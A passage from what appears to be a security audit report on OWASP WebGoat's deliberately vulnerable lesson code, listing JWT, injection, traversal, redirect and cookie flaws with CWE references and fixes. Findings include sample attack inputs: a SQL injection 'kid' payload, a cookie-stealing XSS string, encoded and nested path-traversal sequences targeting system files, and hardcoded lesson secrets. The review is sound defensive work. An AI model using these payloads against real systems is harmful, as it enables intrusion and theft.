    Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
user = (String) jwt.getBody().get("user");
refreshToken = (String) json.get("refresh_token");
} catch (ExpiredJwtException e) {
user = (String) e.getClaims().get("user");
refreshToken = (String) json.get("refresh_token");
}
...
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
```
- **Explanation**: The user identity for the new token pair is taken from whatever JWT the client presents — including an **expired** one (the `ExpiredJwtException` branch still extracts and trusts the `user` claim) — and the refresh token in `validRefreshTokens` is a global, unbounded list not associated with any user or session. An attacker who obtains any single valid refresh token (e.g., one leaked from another user's session, since all tokens are stored in one shared static list) can pair it with any old/expired JWT of a victim to mint a fresh access token with the victim's identity. Expired access tokens should be rejected, and refresh tokens must be cryptographically bound to the specific user/session that was issued them.

### [MEDIUM] Access token is issued without an expiration claim (tokens never expire)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69-74`
- **CWE**: CWE-613
- **Evidence**:
```java
String token =
    Jwts.builder()
        .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: `setClaims()` replaces the builder's entire claim set, so the previously set `iat` (which is also wrongly set 10 days in the future) is discarded, and no `exp` is ever set. The resulting access token has no expiration and remains valid indefinitely. A stolen access token (or one forged via the hardcoded key) can be replayed forever with no time bound, amplifying the impact of token theft. Additionally, since the parser does enforce expiry when an `exp` is present, the absence of `exp` means the `ExpiredJwtException` handling is dead code for tokens minted here.

### [MEDIUM] Hardcoded user password in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
...
if ("Jerry".equalsIgnoreCase(user) && PASSWORD.equals(password)) {
```
- **Explanation**: The login credential for user "Jerry" is hardcoded in the source and is publicly visible to anyone who can read the repository, decompiled binary, or this file. Any attacker can authenticate as Jerry at `/JWT/refresh/login` and obtain a valid access token and refresh token. Credentials must be stored as salted hashes in a credential store, not as plaintext constants in code.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] JWT signing key brute-forceable due to tiny hardcoded secret wordlist
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-330
- **Evidence**:
```
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
...
.signWith(SignatureAlgorithm.HS256, JWT_SECRET)
```
- **Explanation**: The HMAC-SHA256 signing key for all tokens issued by `getSecretToken()` and verified in `login()` is one of only five fixed dictionary words (Base64-encoded). An attacker can capture any legitimate token (issued publicly by the `/JWT/secret/gettoken` endpoint) and brute-force the key against the entire candidate set in microseconds. Once the secret is recovered, the attacker can forge arbitrary JWTs — e.g., a token with `username=WebGoat` (bypassing the check at line 70) or any other identity/role claims — which the endpoint at `/JWT/secret` will accept as validly signed. A JWT secret must be a high-entropy random value of sufficient length, not a word selected from a hardcoded list. (Additionally, selection via `java.util.Random` rather than `SecureRandom` is insecure for any security-relevant value, CWE-338.)

### [LOW] Internal parsing exception details disclosed in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:76-77`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
  return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the JWT parser is returned in the HTTP response body. This leaks implementation details of the token-parsing/validation path (library, error types, failure points) to untrusted callers, aiding attackers in probing how tokens are validated. Error responses should return a generic message and log the detailed exception server-side.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded and weak JWT signing key allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key) / CWE-798 (Hard-coded Credentials)
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
```java
.signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
```
- **Explanation**: The HMAC signing secret is a hardcoded constant whose value is merely the Base64 encoding of the low-entropy dictionary word `"victory"` (`djY9...`, trivially brute-forceable or recoverable from source/jar). An attacker who recovers this key can forge arbitrary JWTs signed with HS512. This directly defeats the authorization checks in this endpoint: the `resetVotes` handler (line 202) grants privileged vote-reset action solely based on the attacker-controlled `admin` claim, so a forged token with `{"admin":"true","user":"Tom"}` yields full admin capability. Any other endpoint trusting tokens signed with this shared secret is likewise compromised. Secrets must be generated randomly per deployment, stored outside source code (e.g., vault/env), and rotated.

### [MEDIUM] User authentication via substring match allows identity spoofing
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```
if (validUsers.contains(user)) {
```
with `private static String validUsers = "TomJerrySylvester";` (line 57) and the same pattern at line 144 and 180.
- **Explanation**: `String.contains()` performs a substring check against the concatenated username list, not an exact membership test. Any string that is a substring of `"TomJerrySylvester"` — e.g. `omJe`, `rrySyl`, or even a single character — passes the login check at line 111, receives a valid signed JWT, and subsequently passes the authorization checks in `getVotes` (line 144) and `vote` (line 180). An attacker can therefore authenticate as an arbitrary fabricated identity (and in `getVotes` gain the non-guest `UserView` serialization), bypassing the intended allow-list of the three real users. Exact matching against a parsed set of usernames is required.

### [LOW] Session token cookie set without HttpOnly/Secure attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie carrying the signed JWT is added without `HttpOnly`, `Secure`, or `Path`/`SameSite` attributes. Any XSS in the application can read the bearer token via `document.cookie` and replay it to impersonate the user (including voting or, with a forged token, admin actions). Use `ResponseCookie`/`Set-Cookie` with `HttpOnly`, `Secure`, and `SameSite` attributes.

### [LOW] Internal exception details disclosed in error response
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:210`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
return failed(this).feedback("jwt-invalid-token").output(e.toString()).build();
```
- **Explanation**: The `JwtException` message (including the jjwt parsing failure detail) is returned verbatim in the response body. This leaks internals of the token-validation path (e.g., which signature/claim check failed) to unauthenticated attackers, aiding them in crafting tokens that pass specific validation stages. Return a generic error message and log the details server-side instead.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection in JWT `kid` header lookup allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
public byte[] resolveSigningKeyBytes(JwsHeader header, Claims claims) {
  final String kid = (String) header.get("kid");
  try (var connection = dataSource.getConnection()) {
    ResultSet rs =
        connection
            .createStatement()
            .executeQuery(
                "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value comes directly from the attacker-supplied JWT header and is concatenated into a SQL query without any parameterization. An attacker crafts a token whose header contains a `kid` such as `x' UNION SELECT '<base64 key under their control>' -- ` (or `x' OR '1'='1` to make a known key resolve). The resolver then returns a signing key the attacker knows/controls, so `parseClaimsJws` verifies the forged signature successfully. The attacker can then set `username = "Tom"` in the claims and pass the check at line 95, executing the privileged "reset votes" action on behalf of a legitimate identity. Beyond the immediate authorization bypass, since the query is executed via `Statement.executeQuery` with string concatenation, the database may also permit stacked statements depending on the driver configuration (e.g., H2/MySQL with multi-statement enabled), extending impact to arbitrary data modification. As an additional weakness, the raw `SQLException` message is returned to the user (lines 81, 88), leaking database error details that facilitate crafting the injection payload.

### [LOW] SQL exception details disclosed in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:87-88`
- **CWE**: CWE-209
- **Evidence**:
```java
if (errorMessage[0] != null) {
  return failed(this).output(errorMessage[0]).build();
}
```
- **Explanation**: The raw database exception message is included in the response body returned to the client. An attacker injecting into `kid` receives database error details (table/column names, SQL dialect, driver info), which directly aids exploitation of the SQL injection above.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [HIGH] Password written to application logs (Cleartext Logging of Sensitive Information)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
private final String password;

public LogBleedingTask() {
  this.password = UUID.randomUUID().toString();
  log.info(
      "Password for Admin: {}",
      Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
}
```
- **Explanation**: The credential protecting the `/LogSpoofing/log-bleeding` endpoint is generated at startup and written in plaintext (merely Base64-encoded, which is trivially reversible — not encryption) into the application log via `log.info`. Anyone who can read log files — log aggregation systems, CI/CD log pipelines, shared hosting logs, monitoring dashboards, or an attacker who achieves local/logfile read access — obtains the Admin password immediately. This is exactly the "log bleeding" exposure the lesson teaches, and the fix in production code is to never write secrets to logs (or to redact them). Impact: full authentication bypass for this endpoint by any actor with log access.

### [LOW] Non-constant-time password comparison enables timing side channel
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:43`
- **CWE**: CWE-208
- **Evidence**:
```java
if (username.equals("Admin") && password.equals(this.password)) {
```
- **Explanation**: `String.equals` short-circuits on the first mismatching character, so response time varies with the number of matching leading characters of the submitted password. An attacker sending candidates repeatedly over a low-jitter connection can statistically recover the secret character by character. Severity is LOW here because the secret is a high-entropy UUID and network jitter makes exploitation difficult, but for credential comparison code the correct primitive is `MessageDigest.isEqual` (constant-time comparison).

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [HIGH] Log injection / log spoofing via unsanitized user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:23-33`
- **CWE**: CWE-117
- **Evidence**:
```
public AttackResult completed(@RequestParam String username, @RequestParam String password) {
  ...
  username = username.replace("\n", "<br/>");
  ...
  if (username.indexOf("<br/>") < username.indexOf("admin")) {
    return success(this).output(username).build();
  }
```
- **Explanation**: The endpoint accepts attacker-controlled `username` data that is intended to end up in a log record (the endpoint exists to grade the log-spoofing attack). Newlines in the input are converted to `<br/>` and the input is accepted as "successful" whenever a line break precedes the string `admin`, i.e. an attacker can inject forged log lines such as `admin\nINFO: Login successful for admin` and have them recorded verbatim in the application log. There is no sanitization/allow-listing of the loggable characters (e.g. stripping CR/LF, escaping, or structured-logging encoders), so an attacker can forge additional log entries, hide their own activity among fake benign entries, and corrupt log integrity / mislead forensic analysis and alerting.

### [MEDIUM] Reflected XSS in attack result output due to insufficient tag filtering
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-34`
- **CWE**: CWE-80
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The raw user-supplied `username` is echoed back in the `AttackResult.output` with only `<p>` and `<div>` blocked; all other HTML/JavaScript payloads pass through unescaped (this filter is trivially bypassed in the intended lesson solution, which requires `<br/>` to be present in the output). Any payload such as `<br/><img src=x onerror=alert(document.cookie)>admin` or `<br/><script>...</script>admin` is reflected back and, because the WebGoat client renders the result `output` as HTML in the lesson page, it executes in the victim's browser context. An attacker can craft a link/POST to `/LogSpoofing/log-spoofing` that executes arbitrary JavaScript in a logged-in victim's session (session hijacking, CSRF-style actions within the application). Output should be HTML-encoded (or the browser should receive it as plain text), never partially filtered by blacklisting two tags.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with fast digest and predictable static salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-39`
- **CWE**: CWE-760 (Use of a One-Way Hash with a Predictable Salt), CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are transformed with a single iteration of SHA-256 using a global, static salt (`passwordSalt`) that is identical for every user and passed in from outside, plus the username as an additional predictable component. A single SHA-256 computation costs ~billions of guesses per second on commodity GPUs, so if this hash value is ever exposed (it is stored in the `userHash` field and exposed via the Lombok `@Getter`, including through any accidental serialization/logging of `DisplayUser`), an attacker can mount rapid offline dictionary/brute-force attacks and recover most users' plaintext passwords, since salts that are static and predictable provide no protection against precomputed/rainbow-table attacks across deployments. Password storage/derivation must use a purpose-built slow KDF (bcrypt, scrypt, PBKDF2, or Argon2) with per-user random salts; a single fast digest with a shared static salt is not a safe password-hashing primitive.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

The file only declares lesson metadata and two constant strings. While the constants `PASSWORD_SALT_SIMPLE` and `PASSWORD_SALT_ADMIN` have names suggesting insecure salt usage, they are not used in any cryptographic operation within this file, no hard-coded credentials or secrets are present, and there is no executable logic, endpoint, or data flow that could be exploited here. Any misuse of these salts would occur in other files (not shown), which is where the actual weakness would need to be reported.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level access control on user creation endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-81`
- **CWE**: CWE-862
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The `addUser` handler maps to both `/access-control/users` and `/access-control/users-admin-fix` but performs **no authorization check** — unlike `usersFixed()`, which at least verifies `currentUser.isAdmin()`. Any authenticated (or, depending on global config, even unauthenticated) user can POST a JSON `User` object to the admin endpoint and have it persisted. Because the entire `User` entity is bound directly from the request body (`@RequestBody User newUser`) and passed straight to `userRepository.save()`, the attacker also controls every field of the entity, including any `admin`/role flag — enabling mass assignment (CWE-915) to create a privileged account. Impact: full privilege escalation and persistence of unauthorized accounts.

### [MEDIUM] User listing endpoints disclose all users' data without role enforcement
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59`
- **CWE**: CWE-200
- **Evidence**:
```java
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
  ...
    displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
...
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: Both `listUsers()` and `usersService()` return every user in the repository to any caller, with no role or ownership check. The `DisplayUser` is constructed with a password salt constant (`PASSWORD_SALT_SIMPLE`), indicating that password material (hash/salted hash) is rendered in the view/JSON response. Any user enumerating `/access-control/users` obtains the full user list including password hashes and salts, which can be cracked offline and used for account takeover. Note the contrast with `usersFixed()`, which correctly gates on `isAdmin()` — the unguarded GET endpoints on the same path constitute the access-control gap.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no allow-listing or validation of the target. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` (also `//evil.example.com`, or `https://trusted.com@evil.com`) that, when clicked by a victim, causes the trusted application to issue a 302 redirect to an attacker-controlled site. This enables phishing campaigns that appear to originate from the legitimate domain, and can be abused to launder OAuth/OIDC authorization-code flows (redirect_uri manipulation) or bypass URL-based filters. Impact is primarily phishing/social-engineering and trust abuse; there is no direct code execution, hence MEDIUM severity.

Note: the code comment indicates this is an intentionally vulnerable lesson endpoint (WebGoat); if this endpoint is reachable in a production-style deployment, it should be validated (scheme/host allow-list) or clearly sandboxed away from real user traffic.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

The shown file only defines controller endpoints and delegates the actual file handling logic to `ProfileUploadBase`, whose implementation is not part of the reviewed code. Within the code shown there is no direct handling of file paths, filename sanitization, or content processing that could be assessed as vulnerable. (Note: if `ProfileUploadBase` were in scope, the known path traversal issue in `execute()` would need to be evaluated there.)

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in uploaded file name allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` comes directly from the multipart request and is concatenated into the destination path with no sanitization or canonical-path check before the write. An attacker supplies `fullName=../../etc/cron.d/evil` (or any `../`-relative target such as `../../../webapps/shell.jsp`) along with an arbitrary file body, and the file contents are written outside the intended per-user upload directory with the privileges of the application process. The `attemptWasMade()` canonical-path check only runs *after* the file has already been written, so it detects the traversal for the lesson's success condition but does not prevent the write. Impact: arbitrary file creation/overwrite on the server (potential RCE when overwriting configuration, scripts, or deployable artifacts).

### [HIGH] Path traversal in username allows arbitrary directory deletion and creation
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70-74`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: `username` is attacker-controlled and is not validated or canonicalized before being appended to the base directory path. A username such as `../../..` resolves the "upload directory" to a parent of the WebGoat home (e.g., the application root or system directory). Because `FileSystemUtils.deleteRecursively()` runs on that resolved path, an attacker can trigger **recursive deletion of arbitrary directories** reachable by the process (denial of service / destructive integrity impact), and `Files.createDirectories()` then recreates a controlled directory tree at an attacker-chosen location.

### [LOW] Unvalidated username in profile-picture retrieval path
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:103`
- **CWE**: CWE-22
- **Evidence**:
```java
var profilePictureDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
var profileDirectoryFiles = profilePictureDirectory.listFiles();
```
- **Explanation**: The username is used unsanitized to resolve the directory that is read from disk, enabling path traversal to point at arbitrary directories. Exploitation is partially mitigated by the extension filter (`jpg`/`png`) and the fact that only the first entry is read, so it primarily enables reading image-named files outside the intended directory; however, the traversal itself is real and should be rejected.

**Note**: this is intentionally vulnerable lesson code (WebGoat path-traversal lesson), but the traversal primitives above are genuinely exploitable by any authenticated user hitting the endpoint.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Insecure blacklist sanitization allows path traversal bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only protection against path traversal is a naive blacklist removal of the literal string `"../"` from the user-supplied `fullName` parameter. `String.replace()` strips all occurrences in a single pass, but it does not handle nested or encoded sequences that reassemble into traversal tokens after sanitization. For example, the input `....//....//etc/passwd` becomes `../../etc/passwd` after the removal (the inner `../` is formed by the leftover characters), and sequences such as `..././` behave the same way. An attacker can therefore submit a crafted `fullNameFix` (or a filename within the multipart upload) containing these sequences, causing the downstream file write/read in `ProfileUploadBase` to escape the intended upload directory. Impact is arbitrary file write/overwrite (via the upload) and arbitrary file read (via `getProfilePicture`) anywhere the server process can reach — including overwriting application configuration or reading sensitive files such as private keys — with the privileges of the WebGoat process. A robust fix requires canonicalization (e.g., `Path.normalize()` + `startsWith(baseDir)` containment check) instead of blacklisting, or generating server-side filenames and ignoring user-supplied paths entirely.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal — arbitrary file read via URL-encoded input bypassing blacklist filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:99-101`
- **CWE**: CWE-22
- **Evidence**:
```
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter checks the **raw** query string for `..` and `/`, but `request.getParameter("id")` returns the **URL-decoded** value. An attacker sends `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret` — the raw query string contains neither `..` nor `/`, so the guard passes, while the decoded `id` becomes `../../path-traversal-secret`, resolving `new File(catPicturesDirectory, "../../path-traversal-secret.jpg")` outside the intended directory. Since the resulting file name contains `path-traversal-secret.jpg`, the file contents are returned verbatim (lines 103-106). More generally, any `../` sequence (URL-encoded) allows reading arbitrary `.jpg`-suffixed files anywhere on the server filesystem reachable by traversal, leaking sensitive file contents. The mitigation is broken because it validates pre-decoded input instead of normalizing and validating the resolved canonical path (e.g., verify the resolved path starts with the base directory).

### [MEDIUM] Directory listing disclosure on missing file
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-538
- **Evidence**:
```
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the endpoint returns a comma-separated listing of **all files in the target directory** (`catPicture.getParentFile().listFiles()`). Because `id` is attacker-controlled (subject to the bypassable filter above), an attacker can point `id` at nonexistent subpaths and enumerate directory contents on the server (e.g., discover the existence and names of sensitive files such as the secret file, upload directories, or configuration files), facilitating further attacks.

### [LOW] Reflected value in Location header of redirect URI
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:111,115`
- **CWE**: CWE-113
- **Evidence**:
```
.location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
```
- **Explanation**: The user-controlled `id` parameter (after decoding, e.g. containing `%0d%0a`-derived characters if they survive `URI` parsing constraints) is concatenated into the `Location` header value without encoding. The `new URI(...)` constructor rejects most CRLF/control characters (throwing `URISyntaxException`), which limits exploitation to header manipulation with characters `URI` accepts, so this is a weak, partially mitigated reflected-injection sink rather than a reliably exploitable HTTP response splitting — but it reflects unsanitized attacker input into a response header and should be URL-encoded.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip — arbitrary file write via unvalidated ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22 (also CWE-409)
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name (`e.getName()`) is used directly to build the extraction path without any validation or canonicalization. An attacker uploads a crafted ZIP archive containing an entry named e.g. `../../../../../etc/cron.d/pwn` or `../../../../webgoat/server/…` — `new File(parent, "../../…")` resolves outside `tmpZipDirectory` and `Files.copy` with `REPLACE_EXISTING` then writes attacker-controlled bytes to an arbitrary location on the server (limited only by the OS user's privileges). This allows overwriting configuration files, webshell placement, or corrupting critical files (RCE/DoS depending on context). The check at line 58 only verifies the *outer* file name ends with `.zip`; it does nothing to sanitize entry names.

### [HIGH] Path traversal in uploaded file destination via `getOriginalFilename()`
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `MultipartFile.getOriginalFilename()` is client-controlled and may contain path components (e.g. `../../evil.zip` — possible in raw multipart requests regardless of browser behavior). `Path.resolve()` keeps such relative components, so the multipart body's bytes are written outside the temporary directory to an attacker-chosen path with `REPLACE_EXISTING` semantics (implicitly in `FileCopyUtils.copy`). This gives an arbitrary file write primitive independent of the ZIP entry issue above. The only restriction is the `.zip` suffix check on the filename, which is trivially satisfied (e.g. `../../../tmp/evil.zip`).

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Forgable authentication cookie without integrity protection leads to authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-97`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-347
- **Evidence**:
```java
private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
        cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
        ...
    }
    if (users.containsKey(cookieUsername)) {
        if (cookieUsername.equals(ATTACK_USERNAME)) {
            return success(this).build();
        }
        ...
```
- **Explanation**: The `spoof_auth` cookie is the sole authentication credential for this endpoint, but it is only *encoded* (`EncDec.encode/decode`), not cryptographically signed or encrypted with a server-side secret. Any client can decode a cookie they receive (a valid example is even echoed back in the response at line 80), learn the encoding scheme, re-encode the value `tom`, and replay it. On the next request the cookie login flow trusts the attacker-controlled value and grants access to the `tom` account (line 96-97), fully bypassing password verification. An authentication token derived solely from a user name with reversible, keyless encoding allows trivial session/account impersonation.

### [LOW] Hardcoded plaintext credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Passwords are stored as plaintext string constants in source code. Anyone with access to the source or the compiled artifact can read the credentials for all accounts (including `admin`), and the credentials cannot be rotated without a code change/rebuild. In a production context this constitutes hardcoded credential exposure.

### [LOW] Raw exception message disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
    // for providing some instructive guidance, we won't return 4xx error here
    return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from `EncDec.decode()` is returned verbatim in the HTTP response for arbitrary attacker-supplied cookie values. Exception messages can reveal internal implementation details (class names, encoding/decoding internals, stack-derived information), aiding an attacker in fingerprinting the server and crafting forged cookies.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie values protected by reversible encoding (reversal + hex + base64 + static salt) instead of cryptographic protection
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-29`
- **CWE**: CWE-327
- **Evidence**:
```
    public static String encode(final String value) {
      ...
      String encoded = value.toLowerCase() + SALT;
      encoded = revert(encoded);
      encoded = hexEncode(encoded);
      return base64Encode(encoded);
    }
```
- **Explanation**: The "protection" applied to cookie values is a chain of fully reversible transformations: string reversal, hex encoding, and base64 encoding, plus a simple appended salt. There is no keyed transform, MAC, or encryption. Since the algorithm is public (it ships in the source), an attacker who obtains a single encoded cookie can reverse it step by step (base64-decode, hex-decode, reverse, strip the fixed 10-character suffix) to recover both the plaintext value and the salt. They can then forge arbitrary cookie values with a valid-looking encoding (e.g., `new StringBuilder(value + salt).reverse()` → hex → base64), defeating any server-side trust decision based on the cookie and enabling cookie spoofing / privilege escalation for whatever the cookie represents.

### [LOW] Salt generated with non-cryptographic randomness (`RandomStringUtils.randomAlphabetic`)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:16`
- **CWE**: CWE-338
- **Evidence**:
```
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);
```
